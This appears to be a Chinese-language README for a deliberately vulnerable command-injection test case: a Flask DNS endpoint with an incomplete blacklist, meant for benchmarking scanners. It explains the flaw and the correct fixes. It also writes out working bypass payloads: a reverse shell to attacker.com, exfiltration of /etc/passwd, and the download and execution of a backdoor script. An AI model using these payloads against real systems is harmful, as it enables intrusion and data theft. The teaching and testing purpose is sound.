# Command Injection Test Case 02 - Filter Bypass (Partial Defense)

## 漏洞描述
本测试用例展示了不完整的输入过滤如何被绕过。虽然应用实现了黑名单过滤，但仍存在多种绕过方法。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/tools.py` - 应用输入过滤
- **服务层**: `services/network.py` - 执行网络诊断命令 **(SINK点)**
- **模型层**: `models/execution_log.py` - 执行日志
- **工具类**: `utils/command_sanitizer.py` - 不完整的过滤器

## 数据流
```
HTTP Request (domain parameter)
    ↓
app.py:dns_lookup() [SOURCE]
    ↓
ToolsController.perform_dns_lookup() [PROPAGATION]
    ↓
CommandSanitizer.sanitize_domain() [INCOMPLETE FILTERING]
    ↓
NetworkService.lookup_dns() [SINK - STILL VULNERABLE]
    ↓
subprocess.run(shell=True) [COMMAND EXECUTION]
```

## 防护机制及绕过方法

### DNS查询端点的防护 (`/api/tools/dns/lookup`)

#### 1. 黑名单过滤 (`utils/command_sanitizer.py:12-29`)

**过滤的字符**:
```python
for char in [';', '&', '|', '\n', '\r']:
    sanitized = sanitized.replace(char, '')
```

**问题**:
- 黑名单不完整
- 遗漏了反引号(`)、命令替换($())、括号等危险字符
- 仅移除字符，没有拒绝请求或记录异常

#### 2. 记录类型白名单 (`routes/tools.py:23-25`)

**实现**:
```python
allowed_types = ['A', 'AAAA', 'MX', 'TXT', 'CNAME', 'NS']
if record_type not in allowed_types:
    record_type = 'A'
```

**说明**:
- 这是一个正确的防护措施
- 限制了`record_type`参数的值
- 但`domain`参数仍然存在注入漏洞

#### 3. 绕过方法

虽然过滤了`;`, `&`, `|`等字符，但仍可通过以下方式绕过：

**方法1: 反引号命令替换（未过滤）**
```bash
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d "{\"domain\": \"google.com\`id\`\", \"type\": \"A\"}"
```

**方法2: $()命令替换（未过滤）**
```bash
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com$(whoami)", "type": "A"}'
```

**方法3: 嵌套命令替换**
```bash
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com$(echo $(id))", "type": "A"}'
```

## 完整攻击场景

### 场景1: DNS查询反弹Shell
```bash
# 准备监听
nc -lvnp 4444

# 注入payload（使用反引号）
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d "{\"domain\": \"example.com\`bash -i >& /dev/tcp/attacker.com/4444 0>&1\`\", \"type\": \"A\"}"

# 或使用$()命令替换
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "example.com$(bash -c \"bash -i >& /dev/tcp/attacker.com/4444 0>&1\")", "type": "A"}'
```

### 场景2: 数据外泄
```bash
# 读取敏感文件并发送到攻击者服务器
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "example.com$(curl http://attacker.com/exfil?data=$(cat /etc/passwd | base64))", "type": "A"}'

# 或使用反引号
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d "{\"domain\": \"example.com\`curl attacker.com?data=\$(cat /etc/passwd | base64)\`\", \"type\": \"A\"}"
```

### 场景3: 持久化后门
```bash
# 下载并执行恶意脚本
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d "{\"domain\": \"example.com\`wget http://attacker.com/backdoor.sh -O /tmp/bd.sh; chmod +x /tmp/bd.sh; /tmp/bd.sh &\`\", \"type\": \"A\"}"
```

## 为什么黑名单方法不足

1. **无法枚举所有危险字符**: Shell有太多元字符和语法
2. **编码绕过**: URL编码、Unicode、八进制等
3. **上下文相关**: 不同命令有不同的注入点
4. **新语法**: Shell语法不断演进
5. **组合攻击**: 多种技术组合使用

## 测试方法

```bash
# 测试1: 验证正常功能
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com", "type": "A"}'

# 测试2: 验证过滤器（应该被过滤）
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com; whoami", "type": "A"}'

# 测试3: 绕过 - 反引号注入
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d "{\"domain\": \"google.com\`id\`\", \"type\": \"A\"}"

# 测试4: 绕过 - $()命令替换
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com$(whoami)", "type": "A"}'

# 测试5: 绕过 - 嵌套命令替换
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com$(echo $(uname -a))", "type": "A"}'

# 测试6: 无效记录类型（应该被白名单阻止）
curl -X POST http://localhost:5005/api/tools/dns/lookup \
  -H "Content-Type: application/json" \
  -d '{"domain": "google.com", "type": "INVALID"}'
```

## 正确防护方法

1. **使用参数数组代替shell命令**:
```python
# 不要使用 shell=True
subprocess.run(['dig', domain, record_type, '+short'], shell=False)
```

2. **严格的白名单验证**:
```python
# 验证域名格式
if not re.match(r'^[a-zA-Z0-9.-]+$', domain):
    raise ValueError("Invalid domain")
```

3. **使用专门的库而非系统命令**:
```python
import dns.resolver
# 使用dnspython库替代dig命令
answers = dns.resolver.resolve(domain, record_type)
```

4. **永远不要使用shell=True**

## 预期检测
静态扫描工具应该检测到:
- 使用黑名单而非白名单进行输入验证
- 黑名单不完整，遗漏关键字符
- 仍然使用`shell=True`
- 过滤后的输入仍可能包含恶意payload
- 缺少输入格式的严格验证
- 应该使用参数化命令替代字符串拼接
